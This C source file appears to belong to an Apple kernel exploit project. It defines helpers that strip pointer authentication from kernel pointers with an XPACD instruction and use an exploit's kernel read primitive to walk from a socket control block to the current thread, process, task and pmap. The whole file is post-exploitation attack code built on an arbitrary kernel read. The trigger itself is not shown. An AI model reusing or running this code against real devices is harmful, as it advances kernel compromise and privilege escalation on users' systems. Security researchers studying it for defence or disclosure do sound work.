#include "kmem.h"

#include "krw.h"

static bool is_kernel_pointer(uint64_t address) {
    return (address >> 48) == 0xffff;
}

uint64_t clearsword_normalize_kernel_pointer(uint64_t pointer) {
    register uint64_t address __asm__("x0") = pointer;
    __asm__(".long 0xdac147e0" : "+r"(address)); // XPACD
    if ((address >> 32) > 0xffff) {
        address |= g_ctx.offsets.kernel_pointer_sign_mask;
    }
    return address;
}

static uint64_t strip_kernel_pointer(uint64_t pointer) {
    return clearsword_normalize_kernel_pointer(pointer);
}

static bool read_kernel_pointer(uint64_t base, uint64_t offset,
                                const char* field, uint64_t* value) {
    base = strip_kernel_pointer(base);
    if (!is_kernel_pointer(base) || base > UINT64_MAX - offset ||
        !is_kernel_pointer(base + offset)) {
        LOG_ERR("invalid base for %s: %#llx", field, base);
        return false;
    }

    uint64_t raw_value = early_kread64(base + offset);
    *value = strip_kernel_pointer(raw_value);
    if (!is_kernel_pointer(*value)) {
        LOG_ERR("invalid %s pointer: raw %#llx, stripped %#llx", field,
                raw_value, *value);
        return false;
    }
    return true;
}

// NOTE: this is not part of the original exploit
// but shows us how to find interesting structs from socket so_background_thread
uint64_t find_self_proc(void) {
    uint64_t control_socket_addr = 0;
    uint64_t self_thread = 0;
    uint64_t self_thread_ro = 0;
    uint64_t self_proc = 0;
    if (!read_kernel_pointer(g_ctx.control_socket_pcb,
                             g_ctx.offsets.inpcb_inp_socket,
                             "inpcb->inp_socket", &control_socket_addr) ||
        !read_kernel_pointer(control_socket_addr,
                             g_ctx.offsets.socket_so_background_thread,
                             "socket->so_background_thread", &self_thread) ||
        !read_kernel_pointer(self_thread, g_ctx.offsets.thread_t_ro,
                             "thread->thread_ro", &self_thread_ro) ||
        !read_kernel_pointer(self_thread_ro, g_ctx.offsets.thread_ro_proc,
                             "thread_ro->proc", &self_proc)) {
        return 0;
    }
    return self_proc;
}

uint64_t task_from_proc(uint64_t proc) {
    uint64_t proc_ro = 0;
    uint64_t task = 0;
    if (!read_kernel_pointer(proc, g_ctx.offsets.proc_p_ro,
                             "proc->p_ro", &proc_ro) ||
        !read_kernel_pointer(proc_ro, g_ctx.offsets.proc_ro_task,
                             "proc_ro->task", &task)) {
        return 0;
    }
    return task;
}

uint64_t pmap_from_task(uint64_t task) {
    uint64_t task_map = 0;
    uint64_t pmap = 0;
    if (!read_kernel_pointer(task, g_ctx.offsets.task_map,
                             "task->map", &task_map) ||
        !read_kernel_pointer(task_map, 0x40, "map->pmap", &pmap)) {
        return 0;
    }
    // uint64_t tte = early_kread64(pmap);
    // uint64_t ttep = early_kread64(pmap + 0x8);
    return pmap;
}
